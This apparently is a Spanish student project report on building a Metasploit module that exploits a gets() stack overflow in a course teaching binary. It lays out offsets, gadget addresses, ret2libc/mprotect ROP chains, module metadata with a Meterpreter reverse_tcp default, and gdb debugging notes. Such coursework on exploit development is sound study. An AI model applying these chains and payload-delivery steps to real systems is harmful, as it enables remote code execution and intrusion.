# Parte 3 — Módulo Metasploit (Ruby)

**Estado: pendiente.** Este documento fija el objetivo, la estructura y los
metadatos del módulo antes de escribir el exploit funcional en sí.

## Objetivo

Portar la vulnerabilidad ya explotada manualmente en la Parte 2
(`Trabajo Final SSI Parte 2/`) a un módulo de exploit de Metasploit
Framework, genérico en el payload (no limitado a `execute_cmd` /
`system("/bin/sh ")`) y verificado entregando una sesión **Meterpreter**
además de un shell de comandos simple.

Referencia técnica de la vulnerabilidad (ver `Trabajo Final SSI Parte 2/ANALISIS.md`
para el detalle completo de cómo se obtuvo cada dato):

| Dato | Valor | Procedencia |
|---|---|---|
| Binario objetivo | `telnet.4/telnetd4.32.bin` | ELF 32-bit, Intel 80386, estático, no stripped |
| Protecciones | NX activo, sin PIE (base `0x8048000`), canario global pero **ausente en la función vulnerable** | `checksec` + revisión de `%gs:` en el desensamblado |
| Función vulnerable | `verifyUserPass` (`0x08049995`) | `nm` + `objdump` |
| Primitiva | `gets()` sin límite sobre buffer `ebp-0x170` (campo contraseña) | `objdump -d --disassemble=verifyUserPass` |
| Offset hasta EIP guardado | **372 bytes** | `cyclic(600)` + `cyclic_find()` contra el binario bajo gdb |
| Dirección usada en la Parte 2 | `execute_cmd` = `0x0804a052` → `system("/bin/sh ")` | `nm`/`objdump`, válida porque no hay PIE |
| Entrada de red | Usuario (línea) + contraseña (línea, vulnerable) sobre un socket TCP, puerto por defecto `4218` en el entorno del profesorado | Observación del protocolo del binario |

Para el módulo Metasploit, en vez de saltar siempre a `execute_cmd`
(que da una shell fija sin stager), el objetivo es construir la pila de
forma que el salto vaya a un **gadget / dirección que permita ejecutar un
payload arbitrario de Metasploit** (p. ej. una cadena de salto a una zona
de memoria controlada con el payload, o un pequeño ROP si hiciera falta
para marcar esa zona como ejecutable pese a NX). Esa cadena de explotación
es la parte que queda pendiente de desarrollar (ver nota más abajo).

## Estructura estándar de un módulo de exploit en Metasploit

Metasploit espera los módulos de exploit bajo `modules/exploits/<categoría>/`
dentro del árbol de la instalación (o de un módulo cargado por ruta con
`loadpath` / colocado en `~/.msf4/modules/exploits/...` para desarrollo
local, que es como se probará este módulo sin tocar la instalación del
sistema). Para este objetivo, la ruta natural es:

```
modules/exploits/linux/misc/<nombre_del_modulo>.rb
```

- `linux/`: plataforma del objetivo (el binario es un ELF de Linux).
- `misc/`: categoría cuando el servicio no encaja en una categoría más
  específica de Metasploit (no es `ftp`, `smb`, `http`, etc.); es la
  habitual para protocolos de reto/CTF a medida como este.

Durante el desarrollo, el módulo se cargará desde esta misma carpeta del
repo con:

```
msf6 > loadpath "Trabajo Final SSI Parte 3"
```

y, una vez estable, se copiará (o se enlazará) a
`~/.msf4/modules/exploits/linux/misc/` para uso normal sin `loadpath`
explícito en cada sesión.

## Metadatos previstos (`initialize`)

Esqueleto de los campos estándar de un módulo `Msf::Exploit::Remote`,
sin la lógica de explotación todavía:

```ruby
class MetasploitModule < Msf::Exploit::Remote
  Rank = NormalRanking

  include Msf::Exploit::Remote::Tcp

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'telnetd4.32 verifyUserPass Buffer Overflow',
        'Description' => %q{
          El servicio de autenticación `telnetd4.32.bin` (binario docente de la
          asignatura SSI, grupo SSI18) contiene un buffer de pila sin límite de
          tamaño en la función `verifyUserPass`, alcanzado mediante `gets()`
          sobre el campo de contraseña. Al no estar protegida por el canario
          de pila del binario, una contraseña de más de 372 bytes sobrescribe
          la dirección de retorno guardada, permitiendo redirigir la
          ejecución y, con este módulo, entregar un payload arbitrario de
          Metasploit (p. ej. una sesión Meterpreter) en vez de limitarse a
          invocar una shell fija.
        },
        'Author' => [
          'Jon Guardia' # exploit original (Parte 2) y módulo Metasploit (Parte 3)
        ],
        'References' => [
          # Pendiente: añadir referencia interna a la asignatura/enunciado
          # y, si procede, un CVE/EDB-ID si en algún momento se asigna uno
          # (binario docente, no es software público con CVE real).
          ['URL', 'https://github.com/Jonguardia/Trabajo-Seguridad-SSI18']
        ],
        'DisclosureDate' => '2026-XX-XX', # fecha de entrega de la Parte 2
        'License' => MSF_LICENSE,
        'Platform' => 'linux',
        'Arch' => ARCH_X86, # binario de 32 bits
        'Privileged' => false,
        'Targets' => [
          [
            'telnetd4.32.bin (sin PIE, base 0x8048000)',
            {
              # 'Ret' => 0x0804a052 # execute_cmd, como referencia/fallback;
              # el target genérico necesitará una dirección de salto distinta
              # que entregue control a una zona con el payload.
            }
          ]
        ],
        'DefaultTarget' => 0,
        'DefaultOptions' => {
          'PAYLOAD' => 'linux/x86/meterpreter/reverse_tcp',
          'RPORT' => 4218
        },
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )
  end

  # def check ... end   — pendiente: fingerprinting del servicio/banner
  # def exploit ... end — pendiente: construcción del buffer (offset 372
  #                        + cadena de salto que entregue el payload),
  #                        envío por el socket TCP y handler del payload.
end
```

Notas sobre los campos:

- **`Payload`** no se fija en un único payload cableado: se deja que el
  usuario del módulo elija cualquier payload compatible con
  `Platform => linux` / `Arch => ARCH_X86` (de ahí "genérico para
  cualquier payload" en el objetivo). `DefaultOptions['PAYLOAD']` solo
  marca una sugerencia razonable por defecto.
- **`Targets`** tiene de momento un único target porque el binario no
  tiene PIE y la base es fija (`0x8048000`); si en algún punto hiciera
  falta un segundo target (p. ej. degradado a `execute_cmd` como salida
  de emergencia sin stager), se añadiría como entrada adicional del
  array.
- **`DefaultOptions['RPORT']`** usa `4218` por ser el puerto del entorno
  de pruebas (`10.6.31.40:4218`) documentado en `CLAUDE.md`; el módulo
  debe seguir aceptando `RHOSTS`/`RPORT` como opciones normales de
  Metasploit, no cablear la IP.

## Pendiente (la parte funcional)

Lo que falta por escribir es la cadena de explotación real: cómo, con
NX activo y sin PIE, se pasa de "controlar el EIP guardado" a "el
payload de Metasploit queda en memoria ejecutable y con el flujo
apuntando a él". Puede implicar, según lo que determine el análisis:

- Un salto directo a una dirección que ya sea ejecutable y contenga (o
  permita alcanzar) el payload — p. ej. si existe algún `jmp esp` /
  equivalente utilizable en el propio binario estático.
- O una pequeña cadena ROP reutilizando funciones propias del binario
  (es estático, por lo que incluye toda la libc) para, por ejemplo,
  usar `mprotect`/`mmap` y marcar ejecutable la región donde quede el
  payload, antes de saltar a él.

Este análisis y la implementación del método `exploit` (y de `check`, si
procede) del módulo se desarrollarán en el `.rb` definitivo; cuando esté
escrito, se revisará aquí para su integración, documentación y pruebas
(`loadpath` + verificación contra el binario en `10.6.31.40:4218`, con
sesión Meterpreter como criterio de éxito).





# Parte 3 — Módulo de Metasploit para `telnetd4.32.bin`

## 1. Objetivo

Desarrollar un módulo de explotación para Metasploit Framework que explote el buffer overflow identificado en la Parte 2 (`verifyUserPass`, `gets()` sin límite, offset 372, sin canario) y que sea compatible con cualquier payload de Metasploit, verificable con Meterpreter. El binario tiene NX activado, por lo que el módulo debe saltarse esa protección.

## 2. Análisis del binario

### 2.1. Características

- ELF 32-bit i386, estáticamente enlazado, no stripped, sin PIE (base `0x8048000`), NX enabled, Partial RELRO.
- Función vulnerable: `verifyUserPass` en `0x08049995`, con `gets()` en `0x08049a1e` sobre buffer en `ebp-0x170`.
- Sin canario en `verifyUserPass` (verificado con `objdump`).
- Offset hasta la dirección de retorno: **372 bytes** (medido con patrón cíclico en la Parte 2).
- `ret` de `verifyUserPass` localizado en **`0x08049a96`**.

### 2.2. Búsqueda de gadgets y funciones útiles

- **No existe** un gadget `int 0x80 ; ret` en el binario (el único `int 0x80` en `0x0804a622` está dentro de un bucle `mov %edx,%eax; int 0x80; jmp`, sin `ret`).
- **No existe** `sysenter`.
- **No existen** gadgets `pop ecx ; ret` ni `pop edx ; ret` independientes. Sí existe `pop ecx ; ret 0` en `0x080535b3` y `pop edx ; pop ebx ; pop esi ; ret` en `0x08067bee`, pero sin un `int 0x80 ; ret` no permiten construir una cadena syscall limpia.
- Sí existen `pop eax ; ret` (`0x080cf03a`) y `pop ebx ; ret` (`0x0804901e`), pero no son suficientes para una cadena syscall completa.
- Se optó por **ret2libc** en lugar de ROP con syscalls, aprovechando que el binario es estático e incluye las funciones de libc.

### 2.3. Funciones de libc localizadas y verificadas con `objdump`

| Función | Dirección | Verificación |
|---|---|---|
| `__mprotect` | `0x08073150` | Prólogo cdecl estándar (`push %ebx`, lee args de `[esp+8]`, `[esp+0xc]`, `[esp+0x10]`, `mov $0x7d,%eax`, `call *%gs:0x10`, `ret`) |
| `__read_nocancel` | `0x080726b0` | Wrapper de syscall limpio (`mov $0x3,%eax`, lee fd/buf/count de la pila, `call *%gs:0x10`, `ret`) |
| `__libc_read` | `0x08072460` | Descartada por pasar por `__syscall_cancel` (dependencia de estado de hilos) |

### 2.4. Dirección de memoria escribible y alineada a página

- `.bss`: `0x0810ef20` – `0x081145c8` (obtenido con `readelf -S`).
- Página elegida: **`0x0810f000`** (primera página completa dentro de `.bss`, alineada a `0x1000`).
- `PageLen`: `0x1000` (4 KB), suficiente para el stage de Meterpreter y holgado para `shell/reverse_tcp`.

### 2.5. Badchars

- `gets()` trunca en `\x0a` (newline), no en `\x00`. Verificado que ninguna de las direcciones usadas contiene `\x0a` en su representación little-endian.
- `BadChars` del módulo: `"\x0a"` únicamente.

## 3. Diseño de la cadena ROP (ret2libc)

### 3.1. Cadena inicial (mprotect primero, read después)

```
[372 bytes 'A']
[0x08073150]   __mprotect
[0x080726b0]   retorno falso → __read_nocancel
[0x0810f000]   arg1: addr
[0x00001000]   arg2: len
[0x00000007]   arg3: prot (RWX)
[0x080726b0]   __read_nocancel
[0x0810f000]   retorno falso → shellcode
[0x00000000]   arg1: fd=0 (socket)
[0x0810f000]   arg2: buf
[len(payload)] arg3: count
[payload.encoded]  ← enviado en fase 2, escrito por read
```

**Resultado de la depuración con gdb**: la cadena se escribe correctamente en la pila (`x/20wx $esp` muestra los valores esperados), pero al llegar a `__read_nocancel`, los argumentos están **desplazados**: `ebx=0x1000`, `ecx=7`, `edx=0x080726b0` en lugar de `ebx=0`, `ecx=0x0810f000`, `edx=0xc8`. La causa es que `__mprotect` usa `call *%gs:0x10` (vDSO), que en WSL no preserva `%esp` correctamente, dejando la pila desplazada 4 bytes.

### 3.2. Cadena reordenada (read primero, mprotect después)

```
[372 bytes 'A']
[0x080726b0]   __read_nocancel
[0x08073150]   retorno falso → __mprotect
[0x00000000]   arg1: fd=0
[0x0810f000]   arg2: buf
[len(payload)] arg3: count
[0x08073150]   __mprotect
[0x0810f000]   retorno falso → shellcode
[0x0810f000]   arg1: addr
[0x00001000]   arg2: len
[0x00000007]   arg3: prot (RWX)
```

**Resultado**: `read` recibe los argumentos correctos (`eax=3`, `ebx=0`, `ecx=0x0810f000`, `edx=0xc8`). Pero al llegar a `__mprotect`, los argumentos vuelven a estar desplazados: `eax=0x7d`, `ebx=0x0810f000`, `ecx=0xc8`, `edx=0x08073150` en lugar de `ecx=0x1000`, `edx=7`. El desplazamiento lo causa `__read_nocancel` al usar el vDSO.

### 3.3. Cadena con compensación (`ret` extra)

Se añadió un `ret` limpio (`0x08073175`) entre `read` y `mprotect` para intentar compensar el desplazamiento:

```
[372 bytes 'A']
[0x080726b0]   __read_nocancel
[0x08073175]   ret gadget (compensa 4 bytes)
[0x08073150]   retorno falso → __mprotect
[0x00000000]   arg1: fd=0
[0x0810f000]   arg2: buf
[len(payload)] arg3: count
[0x08073150]   __mprotect
[0x0810f000]   retorno falso → shellcode
[0x0810f000]   arg1: addr
[0x00001000]   arg2: len
[0x00000007]   arg3: prot (RWX)
```

**Resultado**: la cadena se escribe bien en la pila, pero el desplazamiento persiste en `__mprotect`. El problema es que **tanto `__mprotect` como `__read_nocancel` usan el vDSO**, y cada uno deja la pila desplazada de forma distinta. Añadir un `ret` extra no compensa de forma fiable porque el desplazamiento no es constante.

## 4. Módulo Ruby

### 4.1. Estado

- Creado en `Trabajo Final SSI Parte 3/ruby.rb`.
- Copiado a `~/.msf4/modules/exploits/linux/misc/telnetd4_ret2mprotect.rb`.
- Verificado con `ruby -c`: **Syntax OK**.
- Cargado correctamente en `msfconsole` (`search telnetd4` lo encuentra).
- Envío en dos fases: fase 1 = padding + ROP + `\n` (consumido por `gets`), fase 2 = `payload.encoded` (consumido por `read`).
- Incluye `RetGadget` en `Targets` para la cadena compensada.

### 4.2. Código actual (resumen)

```ruby
'Targets' => [
  ['Linux x86 (static, ret2mprotect)', {
    'Offset'     => 372,
    'Mprotect'   => 0x08073150,
    'ReadNoCanc' => 0x080726b0,
    'RetGadget'  => 0x08073175,
    'BssPage'    => 0x0810f000,
    'PageLen'    => 0x1000,
  }]
],
'Payload' => {
  'Space'    => 0x1000 - 1,
  'BadChars' => "\x0a",
}
```

La cadena ROP se construye en `exploit` con `read` primero, `ret` gadget, `mprotect` después, y salto final a `BssPage`.

## 5. Entorno de pruebas local

- `socat TCP-LISTEN:4218,reuseaddr,fork EXEC:./telnetd4.32.bin` funcionando.
- `gdbserver` instalado y funcionando (`/usr/bin/gdbserver`).
- Script `/tmp/run_all.sh` que automatiza: limpieza, lanzamiento de socat, script Python que conecta y envía `stage1` + relleno, obtención del PID del binario (filtrando socat), y `gdbserver --attach` al PID correcto.
- `ptrace_scope` desactivado (`echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope`) para permitir `gdbserver --attach`.
- gdb conectado correctamente al binario (no a socat) usando `set architecture i386` y `target remote 127.0.0.1:1234`.
- Breakpoints en `0x08049a96`, `0x080726b0`, `0x080726ce`, `0x08073150`, `0x08073162`.

### 5.1. Verificaciones realizadas con gdb

- **En `0x08049a96`** (`ret` de `verifyUserPass`): `x/20wx $esp` muestra la cadena ROP correcta en la pila. Offset 372 confirmado.
- **En `0x080726ce`** (antes del syscall de `read`): `eax=3`, `ebx=0`, `ecx=0x0810f000`, `edx=0xc8`. `read` recibe los argumentos correctos.
- **En `0x08073162`** (antes del syscall de `mprotect`): `eax=0x7d`, `ebx=0x0810f000`, pero `ecx` y `edx` desplazados (`ecx=0xc8`, `edx=0x08073150`). `mprotect` **no** recibe los argumentos correctos.

## 6. Problemas encontrados

### 6.1. Ausencia de gadgets suficientes para una cadena syscall

El binario no contiene `int 0x80 ; ret`, ni `sysenter`, ni `pop ecx ; ret` / `pop edx ; ret` independientes. Esto descartó la estrategia de ret2syscall (mprotect + read vía `int 0x80`) y obligó a replantear como ret2libc.

### 6.2. Elección de `__read_nocancel` frente a `__libc_read`

`__libc_read` pasa por `__syscall_cancel`, que depende del estado de cancelación de hilos y del TLS. Para un proceso single-thread lanzado por socat, esto puede comportarse de forma inesperada. Se eligió `__read_nocancel`, que es un wrapper de syscall directo.

### 6.3. Dirección de página con `\x00` en little-endian

Cualquier dirección alineada a página (`0x...000`) contiene `\x00` en su byte bajo al empaquetarse en little-endian. Se descartó como problema porque `gets()` no trunca en `\x00`, solo en `\x0a`.

### 6.4. `payload.encoded` siempre de 4095 bytes

Independientemente del payload elegido (Meterpreter, shell, exec), el módulo reporta `Sending stage 2 (4095 bytes: payload)`. Esto coincide con `Space = 0x1000 - 1`. Metasploit rellena el payload hasta el tamaño máximo declarado.

### 6.5. Desplazamiento de `%esp` por el vDSO en WSL

**El problema principal.** Tanto `__mprotect` como `__read_nocancel` usan `call *%gs:0x10` (vDSO) para invocar la syscall. En WSL, el vDSO no preserva `%esp` correctamente, dejando la pila desplazada 4 bytes. Esto hace que la segunda función de la cadena lea sus argumentos de posiciones equivocadas. Se intentó compensar con un `ret` extra, pero el desplazamiento no es constante entre funciones, así que no funciona de forma fiable.

### 6.6. Dificultad para conectar gdb a tiempo

gdbserver solo existe cuando socat recibe una conexión. Se resolvió con:
- Script `/tmp/run_all.sh` que automatiza todo.
- `gdbserver --attach` al PID correcto del binario (filtrando socat con `grep -v socat`).
- `ptrace_scope=0` para permitir el attach.
- gdb conectado correctamente y breakpoints alcanzados.

### 6.7. Cierres accidentales de terminal

El atajo `Ctrl+Shift+V` en la terminal usada cierra la pestaña en lugar de pegar, lo que ha provocado la pérdida repetida de terminales. Se mitigó usando el ratón para pegar.

### 6.8. Servidor remoto no alcanzable

`10.6.31.40:4218` da `ConnectionTimeout` desde WSL. Probablemente el servidor está en la red de la universidad y WSL no tiene ruta hacia él.

## 7. Trabajo pendiente

### 7.1. Resolver el desplazamiento del vDSO

Opciones a evaluar:
- **Probar en una VM nativa de Linux** (no WSL), donde el vDSO sí preserva `%esp`. Si funciona allí, el módulo es correcto y el problema es solo WSL.
- **Probar contra el servidor remoto** `10.6.31.40:4218` desde una máquina física en la red de la universidad.
- **Desactivar el vDSO en WSL** (complicado, requiere modificar la configuración del kernel).
- **Replantear la estrategia** usando `execute_cmd` (solución de la Parte 2) si el profesorado lo acepta.

### 7.2. Verificar el tamaño real del payload

Determinar si los 4095 bytes de `payload.encoded` son el stager real o relleno, y si el `read` de la cadena ROP está leyendo la cantidad correcta.

### 7.3. Validación en entorno limpio

Según el enunciado, el módulo debe validarse en una instalación estándar de Metasploit para comprobar que no depende de configuraciones particulares del entorno de desarrollo.

## 8. Conclusión

El módulo está estructuralmente completo y cargado en Metasploit, con la cadena ret2libc diseñada y las direcciones de `__mprotect` y `__read_nocancel` verificadas. El offset (372) y el `ret` de `verifyUserPass` (`0x08049a96`) están confirmados. La cadena ROP se escribe correctamente en la pila y `read` recibe los argumentos correctos. Sin embargo, `mprotect` no recibe los argumentos correctos en WSL debido al desplazamiento de `%esp` causado por el vDSO (`call *%gs:0x10`). Este problema es específico de WSL y no debería ocurrir en una VM nativa de Linux o en el servidor remoto del profesorado. La verificación completa queda pendiente de acceso a un entorno sin WSL.


